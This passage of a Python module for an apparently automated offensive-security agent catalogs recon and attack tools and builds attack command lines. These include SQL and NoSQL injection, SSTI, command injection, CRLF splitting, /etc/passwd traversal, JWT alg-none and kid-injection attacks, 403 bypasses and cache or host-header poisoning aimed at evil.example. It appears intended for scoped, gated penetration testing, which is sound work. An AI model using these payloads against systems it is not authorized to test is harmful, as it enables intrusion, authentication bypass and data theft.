"""CLI Expert — the agent's hands for security-tool CLIs.

A catalog of real-world offsec CLI tools (projectdiscovery / tomnomnom / ticarpi /
etc.), grouped by purpose and vuln class. The expert picks the right tool for a
state transition (domain -> subdomains -> live hosts -> findings), chains the
output, parses structured results, and records outcomes to memory so the choice
of tool for a class improves over time.

Design rules:
  * Every invocation goes through ToolsAccess.terminal() so scope + audit + the
    operator gate still apply. This module decides WHAT to run; ToolsAccess
    decides WHETHER it runs.
  * Prefer tools that emit JSON (-json / -jsonl). Falls back to line-parsing.
  * A `Chain` is a declarative list of stages; each stage's output becomes the
    next stage's input (stdin or file path).
  * Catalog is extensible: `register_tool(...)` adds a new entry at runtime.
"""
from __future__ import annotations

import json
import os
import shlex
import shutil
import subprocess
import tempfile
import time
from dataclasses import dataclass, field, asdict
from typing import Optional, Iterable


# ----- tool catalog -----------------------------------------------------------

@dataclass
class CliTool:
    name: str                       # friendly name
    bin: str                        # binary on PATH
    purpose: str                    # discover|probe|scan|fuzz|exploit|auth
    vuln_classes: list[str] = field(default_factory=list)   # which classes this helps
    takes: str = "stdin"            # stdin|arg|file
    emits: str = "lines"            # lines|jsonl|json|text
    base_flags: list[str] = field(default_factory=list)
    arg_prefix: Optional[str] = None   # flag that precedes the arg (e.g. "-d", "-u")
    output_flag: Optional[str] = None  # if the tool needs an explicit output flag
    install_hint: str = ""
    notes: str = ""


_CATALOG: dict[str, CliTool] = {
    # ---- discovery: domain -> subdomains -------------------------------------
    "subfinder": CliTool("subfinder", "subfinder", "discover",
                         vuln_classes=["subdomain-takeover", "recon"],
                         takes="arg", arg_prefix="-d", emits="lines",
                         base_flags=["-silent"],
                         install_hint="go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"),
    "amass": CliTool("amass", "amass", "discover",
                     vuln_classes=["subdomain-takeover", "recon"],
                     takes="arg", arg_prefix="-d", emits="lines",
                     base_flags=["enum", "-passive", "-silent"],
                     install_hint="go install github.com/owasp-amass/amass/v4/...@master"),
    # ---- discovery: URL history ---------------------------------------------
    "gau": CliTool("gau", "gau", "discover",
                   vuln_classes=["recon", "xss", "open-redirect", "idor"],
                   takes="stdin", emits="lines",
                   install_hint="go install github.com/lc/gau/v2/cmd/gau@latest"),
    "waybackurls": CliTool("waybackurls", "waybackurls", "discover",
                           vuln_classes=["recon", "xss", "open-redirect"],
                           takes="stdin", emits="lines",
                           install_hint="go install github.com/tomnomnom/waybackurls@latest"),
    "katana": CliTool("katana", "katana", "discover",
                      vuln_classes=["recon", "xss", "idor"],
                      takes="stdin", emits="jsonl",
                      base_flags=["-silent", "-jsonl"],
                      install_hint="go install github.com/projectdiscovery/katana/cmd/katana@latest"),
    # ---- probe: URL list -> live hosts --------------------------------------
    "httpx": CliTool("httpx", "httpx", "probe",
                     vuln_classes=["recon", "subdomain-takeover",
                                   "security-headers-clickjacking", "cors"],
                     takes="stdin", emits="jsonl",
                     base_flags=["-silent", "-json"],
                     install_hint="go install github.com/projectdiscovery/httpx/cmd/httpx@latest"),
    "dnsx": CliTool("dnsx", "dnsx", "probe",
                    vuln_classes=["subdomain-takeover", "recon"],
                    takes="stdin", emits="jsonl",
                    base_flags=["-silent", "-json", "-resp"],
                    install_hint="go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest"),
    # ---- scan: vuln templates ----------------------------------------------
    "nuclei": CliTool("nuclei", "nuclei", "scan",
                      vuln_classes=["cve", "misconfig", "exposure",
                                    "subdomain-takeover", "cors", "ssrf",
                                    "security-headers-clickjacking"],
                      takes="stdin", emits="jsonl",
                      base_flags=["-silent", "-jsonl"],
                      install_hint="go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"),
    # ---- fuzz: param / content discovery ------------------------------------
    "ffuf": CliTool("ffuf", "ffuf", "fuzz",
                    vuln_classes=["recon", "idor", "access-control"],
                    takes="arg", arg_prefix="-u", emits="json",
                    base_flags=["-s"], output_flag="-o",
                    install_hint="go install github.com/ffuf/ffuf/v2@latest"),
    "arjun": CliTool("arjun", "arjun", "fuzz",
                     vuln_classes=["xss", "idor", "ssrf", "sqli"],
                     takes="arg", arg_prefix="-u", emits="json",
                     base_flags=["--quiet"], output_flag="-oJ",
                     install_hint="pipx install arjun"),
    "paramspider": CliTool("paramspider", "paramspider", "fuzz",
                           vuln_classes=["xss", "idor", "ssrf", "open-redirect"],
                           takes="arg", arg_prefix="-d", emits="lines",
                           install_hint="pipx install git+https://github.com/devanshbatham/paramspider"),
    # ---- scan: class-specific ----------------------------------------------
    "dalfox": CliTool("dalfox", "dalfox", "scan",
                      vuln_classes=["xss"],
                      takes="stdin", emits="jsonl",
                      base_flags=["pipe", "--silence", "--format", "json"],
                      install_hint="go install github.com/hahwul/dalfox/v2@latest"),
    "kxss": CliTool("kxss", "kxss", "scan",
                    vuln_classes=["xss"],
                    takes="stdin", emits="lines",
                    install_hint="go install github.com/Emoe/kxss@latest"),
    "sqlmap": CliTool("sqlmap", "sqlmap", "exploit",
                      vuln_classes=["injection-sqli-nosqli"],
                      takes="arg", arg_prefix="-u", emits="text",
                      base_flags=["--batch", "--level=2"],
                      install_hint="pipx install sqlmap"),
    "nosqlmap": CliTool("nosqlmap", "nosqlmap.py", "exploit",
                        vuln_classes=["nosqli", "injection-sqli-nosqli"],
                        takes="arg", arg_prefix="-u", emits="text",
                        install_hint="git clone https://github.com/codingo/NoSQLMap.git"),
    # ---- auth attacks ------------------------------------------------------
    "jwt_tool": CliTool("jwt_tool", "jwt_tool.py", "auth",
                        vuln_classes=["jwt"],
                        takes="arg", arg_prefix="-t", emits="text",
                        base_flags=["-M", "at"],
                        install_hint="git clone https://github.com/ticarpi/jwt_tool.git"),
    "hashcat": CliTool("hashcat", "hashcat", "auth",
                       vuln_classes=["jwt"],
                       takes="arg", emits="text",
                       base_flags=["-a", "0", "-m", "16500"],
                       install_hint="brew install hashcat / apt install hashcat"),
    "nomore403": CliTool("nomore403", "nomore403", "auth",
                         vuln_classes=["403-and-401-bypasses", "access-control"],
                         takes="arg", arg_prefix="-u", emits="json",
                         install_hint="go install github.com/devploit/nomore403@latest"),
    # ---- ssl / tls ---------------------------------------------------------
    "tlsx": CliTool("tlsx", "tlsx", "probe",
                    vuln_classes=["recon", "misconfig"],
                    takes="stdin", emits="jsonl",
                    base_flags=["-silent", "-json"],
                    install_hint="go install github.com/projectdiscovery/tlsx/cmd/tlsx@latest"),
    # ---- generic http ------------------------------------------------------
    "curl": CliTool("curl", "curl", "probe",
                    vuln_classes=["cors", "security-headers-clickjacking",
                                  "host-header-injection", "ssrf", "http-request-smuggling"],
                    takes="arg", emits="text",
                    install_hint="builtin"),
}


def register_tool(tool: CliTool) -> None:
    _CATALOG[tool.name] = tool


def catalog() -> dict[str, CliTool]:
    return dict(_CATALOG)


def is_available(name: str) -> bool:
    t = _CATALOG.get(name)
    if not t:
        return False
    if shutil.which(t.bin):
        return True
    if t.name == "jwt_tool" and shutil.which("jwt_tool"):
        return True
    return False


def available_for_class(vuln_class: str) -> list[CliTool]:
    out = [t for t in _CATALOG.values() if vuln_class in t.vuln_classes]
    return [t for t in out if is_available(t.name)]


# ----- chains -----------------------------------------------------------------

@dataclass
class Stage:
    tool: str                       # catalog key
    extra_flags: list[str] = field(default_factory=list)
    arg: Optional[str] = None       # used when tool.takes == "arg"


@dataclass
class ChainResult:
    chain: list[str]
    stages: list[dict]              # per-stage {tool, rc, lines, elapsed_ms, errors}
    output_lines: list[str] = field(default_factory=list)
    structured: list[dict] = field(default_factory=list)
    ok: bool = True
    error: str = ""


# Named chains per vuln class. Order matters — each stage feeds the next.
CHAINS: dict[str, list[Stage]] = {
    "subdomain-takeover": [
        Stage("subfinder"),
        Stage("dnsx"),
        Stage("httpx", extra_flags=["-status-code", "-tech-detect", "-title"]),
        Stage("nuclei", extra_flags=["-tags", "takeover"]),
    ],
    "recon": [
        Stage("subfinder"),
        Stage("httpx"),
    ],
    "url-discovery": [
        Stage("gau"),
        Stage("httpx"),
    ],
    "xss": [
        Stage("gau"),
        Stage("httpx", extra_flags=["-mc", "200"]),
        Stage("kxss"),
        Stage("dalfox"),
    ],
    "cors": [
        Stage("httpx", extra_flags=["-H", "Origin: https://evil.example.com",
                                     "-include-response-header"]),
    ],
    "jwt": [
        Stage("jwt_tool", extra_flags=["-M", "at"]),
    ],
    "oauth": [
        Stage("gau"),
        Stage("httpx", extra_flags=["-status-code", "-location"]),
        Stage("nuclei", extra_flags=["-tags", "oauth,oidc"]),
    ],
    "api-auth": [
        Stage("httpx", extra_flags=["-status-code", "-tech-detect"]),
        Stage("nuclei", extra_flags=["-tags", "exposure,misconfig,token"]),
    ],
    "headers": [
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
    ],
    "nosqli": [
        Stage("nosqlmap"),
    ],
    "file-upload": [
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
    ],
    "web-cache-poisoning": [
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
    ],
    "403-and-401-bypasses": [
        Stage("nomore403"),
    ],
    "injection-sqli-nosqli": [
        Stage("sqlmap"),
    ],
    "ssti": [
        Stage("httpx", extra_flags=["-status-code"]),
    ],
    "ssrf": [
        Stage("arjun"),
        Stage("httpx", extra_flags=["-status-code"]),
        Stage("nuclei", extra_flags=["-tags", "ssrf"]),
    ],
    "open-redirect": [
        Stage("gau"),
        Stage("httpx", extra_flags=["-status-code", "-location"]),
        Stage("nuclei", extra_flags=["-tags", "redirect"]),
    ],
    "csrf": [
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
    ],
    "graphql": [
        Stage("httpx", extra_flags=["-status-code", "-tech-detect"]),
        Stage("nuclei", extra_flags=["-tags", "graphql"]),
    ],
    "access-control": [
        Stage("nomore403"),
    ],
    "sqli": [
        Stage("sqlmap"),
    ],
    "account-linking": [
        Stage("gau"),
        Stage("httpx", extra_flags=["-status-code", "-location"]),
        Stage("nuclei", extra_flags=["-tags", "oauth,oidc,auth-bypass"]),
    ],
    "mfa": [
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
        Stage("nuclei", extra_flags=["-tags", "mfa,2fa,otp"]),
    ],
    "password-reset": [
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
        Stage("nuclei", extra_flags=["-tags", "token,reset,exposure"]),
    ],
    "websocket": [
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
        Stage("nuclei", extra_flags=["-tags", "websocket"]),
    ],
    "prototype-pollution": [
        Stage("gau"),
        Stage("httpx", extra_flags=["-status-code", "-tech-detect"]),
        Stage("nuclei", extra_flags=["-tags", "prototype"]),
    ],
    "path-traversal": [
        Stage("gau"),
        Stage("httpx", extra_flags=["-status-code"]),
        Stage("nuclei", extra_flags=["-tags", "lfi,traversal"]),
    ],
    "cspt": [
        Stage("gau"),
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
        Stage("nuclei", extra_flags=["-tags", "lfi,csrf,cache"]),
    ],
    "xxe": [
        Stage("httpx", extra_flags=["-status-code", "-tech-detect"]),
        Stage("nuclei", extra_flags=["-tags", "xxe"]),
    ],
    "http-smuggling": [
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
        Stage("nuclei", extra_flags=["-tags", "smuggling,desync"]),
    ],
    "race-conditions": [
        Stage("httpx", extra_flags=["-status-code"]),
    ],
    "business-logic": [
        Stage("httpx", extra_flags=["-status-code", "-tech-detect"]),
    ],
    "deserialization": [
        Stage("httpx", extra_flags=["-status-code", "-tech-detect"]),
        Stage("nuclei", extra_flags=["-tags", "deserialization,java,php"]),
    ],
    "secrets-exposure": [
        Stage("httpx", extra_flags=["-status-code", "-content-length"]),
        Stage("nuclei", extra_flags=["-tags", "exposure,token,config"]),
    ],
    "crlf-injection": [
        Stage("httpx", extra_flags=["-status-code", "-include-response-header"]),
        Stage("nuclei", extra_flags=["-tags", "crlf"]),
    ],
    "command-surface": [
        Stage("httpx", extra_flags=["-status-code"]),
        Stage("nuclei", extra_flags=["-tags", "rce,command"]),
    ],
    "cve": [
        Stage("httpx"),
        Stage("nuclei", extra_flags=["-severity", "medium,high,critical"]),
    ],
    "modern-api": [
        Stage("httpx", extra_flags=["-status-code", "-content-type"]),
        Stage("nuclei", extra_flags=["-tags", "nextjs,trpc,grpc"]),
    ],
    "ai-security": [
        Stage("httpx", extra_flags=["-status-code"]),
        Stage("nuclei", extra_flags=["-tags", "ai,llm,mcp"]),
    ],
}


_CHAIN_ALIASES: dict[str, str] = {
    "oauth-redirect": "oauth",
    "oauth-csrf": "oauth",
    "oauth-pkce": "oauth",
    "oauth-flow": "oauth",
    "oauth-modern": "oauth",
    "oauth-mixup": "oauth",
    "oauth-code": "oauth",
    "oauth-scope": "oauth",
    "oauth-userinfo": "oauth",
    "saml": "oauth",
    "webauthn": "oauth",
    "mass-assignment": "api-auth",
    "session": "api-auth",
    "host-header-injection": "web-cache-poisoning",
    "webhook-security": "api-auth",
    "oauth-native": "oauth",
}


def build_auth_commands(target_url: str, email: str = "victim@example.com") -> dict[str, list[str]]:
    """Build verification CLI commands for AuthN bypass, MFA/OTP bypass, and password reset attacks."""
    return {
        "curl_pw_type_confusion": [
            "curl", "-i", "-s", "-X", "POST", target_url,
            "-H", "Content-Type: application/json",
            "-d", json.dumps({"email": email, "password": True}),
        ],
        "curl_proxy_email_header": [
            "curl", "-i", "-s", "-H", f"X-Forwarded-User: {email}",
            "-H", "X-Auth-Request-Role: admin", target_url,
        ],
        "curl_otp_array_confusion": [
            "curl", "-i", "-s", "-X", "POST", target_url,
            "-H", "Content-Type: application/json",
            "-d", json.dumps({"otp": ["000000"]}),
        ],
        "curl_reset_xfh_poison": [
            "curl", "-i", "-s", "-X", "POST", target_url,
            "-H", "Content-Type: application/json",
            "-H", "X-Forwarded-Host: evil.example",
            "-d", json.dumps({"email": email}),
        ],
    }


def build_sqli_commands(target_url: str) -> dict[str, list[str]]:
    """Build safe SQLi verification and sqlmap CLI commands."""
    sep = "&" if "?" in target_url else "?"
    return {
        "sqlmap_safe": ["sqlmap", "-u", target_url, "--batch", "--level=2", "--risk=1"],
        "sqlmap_json": ["sqlmap", "-u", target_url, "--batch", "--level=3", "--risk=1", "--technique=BE"],
        "curl_quote_probe": ["curl", "-i", "-s", f"{target_url}'"],
        "curl_double_url_bypass": ["curl", "-i", "-s", f"{target_url}{sep}id=1%2527"],
        "curl_jsonb_cast": ["curl", "-i", "-s", f"{target_url}{sep}q=1'::jsonb"],
        "curl_header_xff_probe": ["curl", "-i", "-s", "-H", "X-Forwarded-For: 127.0.0.1'", target_url],
        "curl_cookie_quote": ["curl", "-i", "-s", "-H", "Cookie: pref=1'", target_url],
        "curl_order_by_case": ["curl", "-i", "-s", f"{target_url}{sep}sort=(CASE%20WHEN%201=1%20THEN%201%20ELSE%201/0%20END)"],
    }


def build_ssti_commands(target_url: str, param: str = "q") -> dict[str, list[str]]:
    """Build benign SSTI arithmetic and polyglot probe commands."""
    sep = "&" if "?" in target_url else "?"
    return {
        "curl_jinja_math": ["curl", "-i", "-s", f"{target_url}{sep}{param}=ar7%7B%7B1337*3%7D%7Dz"],
        "curl_el_math": ["curl", "-i", "-s", f"{target_url}{sep}{param}=ar7%24%7B1337*3%7Dz"],
        "curl_bracket_math": ["curl", "-i", "-s", f"{target_url}{sep}{param}=ar7%5B1337*3%5Dz"],
        "curl_multi_polyglot": ["curl", "-i", "-s", f"{target_url}{sep}{param}=ar7%7B%7B1337*3%7D%7D%24%7B1337*3%7D%5B1337*3%5Dz"],
        "curl_header_ssti": ["curl", "-i", "-s", "-H", "Referer: ar7{{1337*3}}${1337*3}[1337*3]z", target_url],
    }


def build_polyglot_commands(target_url: str, param: str = "q") -> dict[str, list[str]]:
    """Build non-destructive HackTricks PoCs & Polyglots diagnostic commands."""
    sep = "&" if "?" in target_url else "?"
    return {
        "curl_multi_context_canary": [
            "curl", "-i", "-s",
            f"{target_url}{sep}{param}=ar7k9z%27%22%3C%3E%7B%7B1337*3%7D%7D%5B1337*3%5D",
        ],
        "curl_html_heading_probe": ["curl", "-i", "-s", f"{target_url}{sep}{param}=ar7k9z%3Cb%3E%3Ch1%3Ez9k7%3C%2Fh1%3E%3C%2Fb%3E"],
        "curl_crlf_query_split": ["curl", "-i", "-s", f"{target_url}{sep}{param}=1%3f%0d%0aX-Janus-CRLF:%20ar7k9z_crlf%0d%0a%0d%0aar7k9z_split_body"],
        "curl_lfi_deep_passwd": ["curl", "-i", "-s", f"{target_url}{sep}{param}=../../../../../../etc/passwd"],
        "curl_open_redirect_triple_slash": ["curl", "-i", "-s", f"{target_url}{sep}next=///evil.example/ar"],
    }


def build_crlf_commands(target_url: str, param: str = "next") -> dict[str, list[str]]:
    """Build HackTricks 0d 0a CRLF injection & response-splitting diagnostic curl commands."""
    sep = "&" if "?" in target_url else "?"
    base_clean = target_url.split("?")[0].rstrip("/")
    return {
        "curl_crlf_standard": ["curl", "-i", "-s", f"{target_url}{sep}{param}=1%0d%0aX-Janus-CRLF:%20ar7k9z_crlf"],
        "curl_crlf_unicode_downcast": ["curl", "-i", "-s", f"{target_url}{sep}{param}=1%E5%98%8D%E5%98%8AX-Janus-CRLF:%20ar7k9z_crlf"],
        "curl_crlf_set_cookie": ["curl", "-i", "-s", f"{target_url}{sep}{param}=1%0d%0aSet-Cookie:%20ar7k9z_ck=1;%20Path=/"],
        "curl_crlf_location": ["curl", "-i", "-s", f"{target_url}{sep}{param}=1%0d%0aLocation:%20https://evil.ar7k9z.example/crlf"],
        "curl_crlf_response_split": ["curl", "-i", "-s", f"{target_url}{sep}{param}=1%0d%0aX-Janus-CRLF:%20ar7k9z_crlf%0d%0a%0d%0aar7k9z_split_body"],
        "curl_crlf_path_unicode": ["curl", "-i", "-s", f"{base_clean}/%E5%98%8D%E5%98%8AX-Janus-CRLF:%20ar7k9z_crlf"],
    }


def build_command_injection_commands(target_url: str, param: str = "cmd") -> dict[str, list[str]]:
    """Build non-destructive HackTricks OS Command & Argument Injection verification commands."""
    sep = "&" if "?" in target_url else "?"
    return {
        "curl_cmdi_quote_concat": ["curl", "-i", "-s", f"{target_url}{sep}{param}=;echo%20ar7k9z%27%27_cmd9x;"],
        "curl_cmdi_subshell_arith": ["curl", "-i", "-s", f"{target_url}{sep}{param}=ar7$((1337+3004))z"],
        "curl_cmdi_ifs_bypass": ["curl", "-i", "-s", f"{target_url}{sep}{param}=;e%27c%27h%27o%27${{IFS}}ar7k9z%22%22_cmd9x;"],
        "curl_cmdi_brace_printf": ["curl", "-i", "-s", f"{target_url}{sep}{param}=;{{printf,ar7k9z%s,_cmd9x}};"],
        "curl_cmdi_windows_caret": ["curl", "-i", "-s", f"{target_url}{sep}{param}=%26%20echo%20ar7k9z%5E_cmd9x%20%26"],
        "curl_cmdi_arg_help_flag": ["curl", "-i", "-s", f"{target_url}{sep}{param}=--help"],
    }


def build_cspt_commands(target_url: str, api_path: str = "/api/v1/token", param: str = "id") -> dict[str, list[str]]:
    """Build Grandmaster CSPT + Erasec + Matan Berson Encoding Levels + Zere Cache Deception curl commands."""
    from urllib.parse import urlparse, urlunparse
    p = urlparse(target_url)
    sep = "&" if "?" in target_url else "?"
    clean_api = "/" + api_path.lstrip("/").rstrip("/")
    base_clean = target_url.split("?")[0].rstrip("/")
    decep_css = urlunparse(p._replace(path=f"/assets/..%2f{clean_api.lstrip('/')}.css", query="ar_cb=1337"))
    return {
        "curl_cspt_dotdot_probe": ["curl", "-i", "-s", f"{target_url}{sep}{param}=../../{clean_api.lstrip('/')}"],
        "curl_cspt_suffix_truncation": ["curl", "-i", "-s", f"{target_url}{sep}{param}=../../{clean_api.lstrip('/')}?ar=1"],
        "curl_cspt_waf_eq_app_dot": ["curl", "-i", "-s", f"{base_clean}/%252e%252e%2f%252e%252e%2f{clean_api.lstrip('/')}"],
        "curl_cspt_waf_lt_app_double": ["curl", "-i", "-s", f"{target_url}{sep}{param}=..%252f..%252f{clean_api.lstrip('/')}"],
        "curl_cspt_waf_gt_app_padding": ["curl", "-i", "-s", f"{base_clean}/a%252fa/../../{clean_api.lstrip('/')}"],
        "curl_cspt_cache_auth_seed": [
            "curl", "-i", "-s", "-H", "X-Auth-Token: <USER_A_TOKEN>", decep_css,
        ],
        "curl_cspt_cache_unauth_replay": ["curl", "-i", "-s", decep_css],
    }


def build_http2_posture_commands(target_url: str) -> dict[str, list[str]]:
    """Build read-only, non-DoS HTTP/2 ALPN & SETTINGS inspection commands."""
    from urllib.parse import urlparse
    p = urlparse(target_url)
    host = p.hostname or "target.example"
    port = p.port or (443 if p.scheme == "https" else 80)
    return {
        "curl_http2_headers": ["curl", "-I", "-s", "--http2", target_url],
        "curl_h2c_upgrade_check": [
            "curl", "-i", "-s", "--http1.1",
            "-H", "Connection: Upgrade, HTTP2-Settings",
            "-H", "Upgrade: h2c",
            "-H", "HTTP2-Settings: AAMAAABkAAQAoAAAAAIAAAAA",
            target_url,
        ],
        "openssl_alpn_h2": ["openssl", "s_client", "-alpn", "h2", "-connect", f"{host}:{port}"],
    }


def build_xs_leak_commands(target_url: str, param: str = "q") -> dict[str, list[str]]:
    """Build non-destructive XS-Leak cross-origin isolation & Fetch-Metadata inspection commands."""
    sep = "&" if "?" in target_url else "?"
    return {
        "curl_cross_site_metadata": [
            "curl", "-i", "-s",
            "-H", "Sec-Fetch-Site: cross-site",
            "-H", "Sec-Fetch-Mode: no-cors",
            "-H", "Sec-Fetch-Dest: document",
            target_url,
        ],
        "curl_search_nomatch_diff": [
            "curl", "-i", "-s",
            "-H", "Sec-Fetch-Site: cross-site",
            f"{target_url}{sep}{param}=__ar_xsleak_nomatch_9x__",
        ],
    }


def build_css_less_commands(target_url: str, param: str = "style") -> dict[str, list[str]]:
    """Build benign CSS breakout & LESS preprocessor diagnostic verification commands."""
    sep = "&" if "?" in target_url else "?"
    return {
        "curl_css_breakout": ["curl", "-i", "-s", f"{target_url}{sep}{param}=ar7k9z--ar%3A1%3B%7Dz9k7"],
        "curl_less_import_ctrl": ["curl", "-i", "-s", f"{target_url}{sep}{param}=%3B%20%40import%20%28inline%29%20%22__ar_ctrl__.css%22%3B"],
    }


def build_403_commands(target_url: str) -> dict[str, list[str]]:
    """Build HackTricks 401/403 consistency check commands."""
    from urllib.parse import urlparse, urlunparse
    p = urlparse(target_url)
    root = urlunparse(p._replace(path="/", query=""))
    trimmed = p.path.lstrip("/")
    return {
        "nomore403": ["nomore403", "-u", target_url],
        "curl_path_dotdot": ["curl", "-i", "-s", urlunparse(p._replace(path=f"/public/../{trimmed}"))],
        "curl_semicolon": ["curl", "-i", "-s", urlunparse(p._replace(path=f"/..;/{trimmed}"))],
        "curl_nextjs_middleware": ["curl", "-i", "-s", "-H", "X-Middleware-Subrequest: middleware:middleware:middleware:middleware:middleware", target_url],
        "curl_bearer_null": ["curl", "-i", "-s", "-H", "Authorization: Bearer null", target_url],
        "curl_x_orig_url": ["curl", "-i", "-s", "-H", f"X-Original-URL: {p.path}", root],
        "curl_ip_header": ["curl", "-i", "-s", "-H", "X-Forwarded-For: 127.0.0.1", target_url],
        "curl_cf_connecting_ip": ["curl", "-i", "-s", "-H", "CF-Connecting-IP: 127.0.0.1", target_url],
        "curl_scheme_https": ["curl", "-i", "-s", "-H", "X-Forwarded-Scheme: https", target_url],
        "curl_frontend_https": ["curl", "-i", "-s", "-H", "Front-End-Https: on", target_url],
        "curl_hop_by_hop_xff": ["curl", "-i", "-s", "--http1.1", "-H", "Connection: close, X-Forwarded-For", target_url],
        "curl_verb_head": ["curl", "-i", "-s", "-X", "HEAD", target_url],
        "curl_http11": ["curl", "-i", "-s", "--http1.1", target_url],
    }


def build_cache_commands(target_url: str) -> dict[str, list[str]]:
    """Build cache-busted CLI verification commands for WCD, special-header poisoning, and CPDoS."""
    sep = "&" if "?" in target_url else "?"
    busted = f"{target_url}{sep}ar_cb=1337"
    return {
        "curl_wcd_segment": ["curl", "-i", "-s", f"{target_url.rstrip('/')}/ar_wcd.css?ar_cb=1337"],
        "curl_wcd_semicolon": ["curl", "-i", "-s", f"{target_url};ar_wcd.css?ar_cb=1337"],
        "curl_xfh_poison": ["curl", "-i", "-s", "-H", "X-Forwarded-Host: evil.example", busted],
        "curl_xf_prefix": ["curl", "-i", "-s", "-H", "X-Forwarded-Prefix: /__ar_prefix__", busted],
        "curl_scheme_http": ["curl", "-i", "-s", "-H", "X-Forwarded-Scheme: http", busted],
        "curl_cpdos_hmo": ["curl", "-i", "-s", "-H", "X-HTTP-Method-Override: HEAD", busted],
        "curl_cpdos_hop_by_hop": ["curl", "-i", "-s", "--http1.1", "-H", "Connection: close, X-Forwarded-Host", busted],
        "curl_cpdos_range_byte": ["curl", "-i", "-s", "-H", "Range: bytes=0-0", busted],
    }


def build_host_header_commands(target_url: str, oob_host: str = "evil.ar7k9z.example") -> dict[str, list[str]]:
    """Build PortSwigger-style CLI verification commands for Host header injection vectors."""
    from urllib.parse import urlparse
    p = urlparse(target_url)
    legit = p.netloc or "target.example"
    path = p.path or "/"
    return {
        "curl_xfh": ["curl", "-i", "-s", "-H", f"X-Forwarded-Host: {oob_host}", target_url],
        "curl_x_forwarded_port": ["curl", "-i", "-s", "-H", f"X-Forwarded-Port: {oob_host}", target_url],
        "curl_x_forwarded_proto": ["curl", "-i", "-s", "-H", "X-Forwarded-Proto: http", target_url],
        "curl_forwarded_rfc7239": ["curl", "-i", "-s", "-H", f"Forwarded: host={oob_host};proto=https", target_url],
        "curl_dup_host": ["curl", "-i", "-s", "-H", f"Host: {legit}", "-H", f"Host: {oob_host}", target_url],
        "curl_abs_url_line": ["curl", "-i", "-s", "--request-target", f"https://{oob_host}{path}", "-H", f"Host: {legit}", target_url],
        "curl_internal_vhost": ["curl", "-i", "-s", "-H", "Host: localhost", target_url],
    }


def build_file_upload_commands(target_url: str, served_url: str = "") -> dict[str, list[str]]:
    """Build safe CLI commands to audit upload validation and file-serving headers."""
    cmds: dict[str, list[str]] = {
        "curl_ct_check": [
            "curl", "-i", "-s", "-X", "POST", target_url,
            "-F", "file=@sample.txt;type=image/png",
        ],
    }
    if served_url:
        cmds["curl_serve_headers"] = ["curl", "-I", "-s", served_url]
    return cmds


def build_nosql_commands(target_url: str, param: str = "username") -> dict[str, list[str]]:
    """Build HackTricks-style CLI commands for NoSQLMap and curl operator probes."""
    nosql_bin = "nosqlmap" if shutil.which("nosqlmap") else "nosqlmap.py"
    return {
        "nosqlmap": [nosql_bin, "-u", target_url],
        "curl_json_ne": [
            "curl", "-i", "-s", "-X", "POST", target_url,
            "-H", "Content-Type: application/json",
            "-d", json.dumps({param: {"$ne": None}, "password": {"$ne": None}}),
        ],
        "curl_json_nin": [
            "curl", "-i", "-s", "-X", "POST", target_url,
            "-H", "Content-Type: application/json",
            "-d", json.dumps({param: {"$nin": ["__ar_impossible_9x__"]}}),
        ],
        "curl_json_expr": [
            "curl", "-i", "-s", "-X", "POST", target_url,
            "-H", "Content-Type: application/json",
            "-d", json.dumps({"$expr": {"$eq": [1, 1]}}),
        ],
        "curl_json_where": [
            "curl", "-i", "-s", "-X", "POST", target_url,
            "-H", "Content-Type: application/json",
            "-d", json.dumps({"$where": "1==1"}),
        ],
        "curl_bracket_ne": [
            "curl", "-i", "-s", f"{target_url}?{param}[$ne]=__ar_none__",
        ],
        "curl_bracket_regex": [
            "curl", "-i", "-s", f"{target_url}?{param}[$regex]=^",
        ],
        "curl_populate_smuggle": [
            "curl", "-i", "-s", f"{target_url}?{param}[match][$where]=1==1",
        ],
        "curl_couch_mango": [
            "curl", "-i", "-s", "-X", "POST", target_url,
            "-H", "Content-Type: application/json",
            "-d", json.dumps({"selector": {"_id": {"$gt": None}}}),
        ],
        "curl_where_true": [
            "curl", "-i", "-s", f"{target_url}?{param}=' || '1'=='1",
        ],
    }


def build_jwt_commands(token: str, target_url: str = "",
                       wordlist: str = "config/payloads/jwt_secrets.txt") -> dict[str, list[str]]:
    """Build HackTricks-style CLI commands for jwt_tool, hashcat, and openssl."""
    jwt_bin = "jwt_tool" if shutil.which("jwt_tool") else "jwt_tool.py"
    cmds: dict[str, list[str]] = {
        "jwt_tool_alg_none": [jwt_bin, token, "-X", "a"],
        "jwt_tool_null_sig": [jwt_bin, token, "-X", "n"],
        "jwt_tool_jwk_inject": [jwt_bin, token, "-X", "i"],
        "jwt_tool_jwks_spoof": [jwt_bin, token, "-X", "s"],
        "jwt_tool_psychic_sig": [jwt_bin, token, "-X", "p"],
        "jwt_tool_confusion": [jwt_bin, token, "-X", "k", "-pk", "public.pem"],
        "jwt_tool_kid_traversal": [jwt_bin, token, "-I", "-hc", "kid", "-hv", "../../../../dev/null"],
        "jwt_tool_kid_sqli": [jwt_bin, token, "-I", "-hc", "kid", "-hv", "' UNION SELECT 'key'-- -"],
        "jwt_tool_crack": [jwt_bin, token, "-C", "-d", wordlist],
        "hashcat": ["hashcat", "-a", "0", "-m", "16500", "jwt.txt", wordlist],
    }
    if target_url:
        cmds["jwt_tool_all"] = [jwt_bin, token, "-M", "at", "-t", target_url]
    return cmds


def register_chain(vuln_class: str, stages: list[Stage]) -> None:
    CHAINS[vuln_class] = stages


# ----- runner -----------------------------------------------------------------

def _build_cmd(tool: CliTool, extra: list[str], arg: Optional[str],
               out_path: Optional[str]) -> list[str]:
    cmd = [tool.bin] + list(tool.base_flags) + list(extra)
    if tool.takes == "arg" and arg:
        if tool.arg_prefix:
            cmd += [tool.arg_prefix, arg]
        else:
            cmd += [arg]
    if tool.output_flag and out_path:
        cmd += [tool.output_flag, out_path]
    return cmd


def _parse_output(tool: CliTool, raw: str, out_file: Optional[str]) -> tuple[list[str], list[dict]]:
    """Return (output_lines, structured_items). Structured is populated when the
    tool emits json/jsonl."""
